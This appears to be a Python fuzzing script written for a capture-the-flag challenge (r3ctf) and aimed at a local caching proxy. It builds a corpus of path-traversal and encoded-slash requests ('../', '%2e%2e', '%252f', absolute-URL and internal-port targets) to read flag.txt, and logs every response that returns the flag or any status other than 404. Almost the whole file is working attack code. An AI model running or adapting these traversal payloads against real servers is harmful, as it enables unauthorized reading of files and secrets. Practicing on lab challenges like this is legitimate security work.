#!/usr/bin/env python3
from __future__ import annotations

import hashlib
import itertools
import json
import socket
import time
from pathlib import Path


ROOT = Path(__file__).resolve().parent
SENTINEL = "r3ctf{LOCAL_SENTINEL_FLAG_PRESENT_PROBE}"


def request(target: str) -> dict[str, object]:
    raw = f"GET {target} HTTP/1.1\r\nHost: localhost\r\nAccept: */*\r\nConnection: close\r\n\r\n"
    with socket.create_connection(("127.0.0.1", 8080), timeout=5) as s:
        s.settimeout(5)
        s.sendall(raw.encode("latin1", "replace"))
        data = b""
        while b"\r\n\r\n" not in data:
            chunk = s.recv(65536)
            if not chunk:
                break
            data += chunk
        if b"\r\n\r\n" in data:
            head, body = data.split(b"\r\n\r\n", 1)
        else:
            head, body = data, b""
        headers = {}
        for line in head.split(b"\r\n")[1:]:
            if b":" in line:
                k, v = line.split(b":", 1)
                headers[k.decode("latin1").lower()] = v.strip().decode("latin1")
        n = int(headers.get("content-length", "0") or "0")
        while len(body) < n:
            chunk = s.recv(65536)
            if not chunk:
                break
            body += chunk
    status_line = head.split(b"\r\n", 1)[0].decode("latin1", "replace")
    parts = status_line.split(" ", 2)
    body = body[:n]
    text = body.decode("utf-8", "replace")
    return {
        "status": int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 0,
        "cache": headers.get("x-p1groxy-cache"),
        "location": headers.get("location"),
        "sha256": hashlib.sha256(body).hexdigest(),
        "body_len": len(body),
        "prefix": text[:120],
        "has_sentinel": SENTINEL in text,
        "has_flagish": "r3ctf{" in text or "R3CTF{" in text,
    }


def wait_ready() -> None:
    deadline = time.time() + 20
    while time.time() < deadline:
        try:
            if request("/healthz")["status"] == 200:
                return
        except Exception:
            pass
        time.sleep(0.4)
    raise SystemExit("not ready")


def corpus() -> list[str]:
    flag_names = ["flag.txt", "flag%2etxt", "%66lag.txt", "fl%61g.txt", "flag%252etxt"]
    slash = ["/", "//", "/%2f", "/%252f"]
    dot = ["..", "%2e%2e", "%252e%252e", "."]
    prefixes = ["", "/static", "/static/app.css", "/edge/routing/x", "/status", "/api/status"]
    out = set()
    for name in flag_names:
        out.add("/" + name)
        for pre in prefixes:
            for depth in range(1, 6):
                segs = [pre] if pre else [""]
                segs += [".."] * depth + [name]
                out.add("/".join(segs).replace("//", "/"))
                out.add((pre + "/" if pre else "/") + ("%2e%2e/" * depth) + name)
                out.add((pre + "/" if pre else "/") + ("..%2f" * depth) + name)
    for a, b, name in itertools.product(slash, dot, flag_names):
        out.add(a + b + a + name)
    out |= {
        "http://127.0.0.1:15081/flag.txt",
        "http://127.0.0.1:15081/%2fflag.txt",
        "http://example.invalid/flag.txt",
        "http://example.invalid/static/../../../../flag.txt",
    }
    return sorted(x for x in out if x)


def main() -> None:
    wait_ready()
    rows = []
    hits = []
    for target in corpus():
        resp = request(target)
        row = {"target": target, "response": resp}
        rows.append(row)
        if resp["has_sentinel"] or resp["has_flagish"] or resp["status"] != 404:
            hits.append(row)
    out = {"count": len(rows), "hits_or_non404": hits, "rows": rows, "generated_at": int(time.time())}
    (ROOT / "flag_path_corpus_results.json").write_text(json.dumps(out, indent=2, sort_keys=True))
    print(json.dumps(out, indent=2, sort_keys=True))


if __name__ == "__main__":
    main()
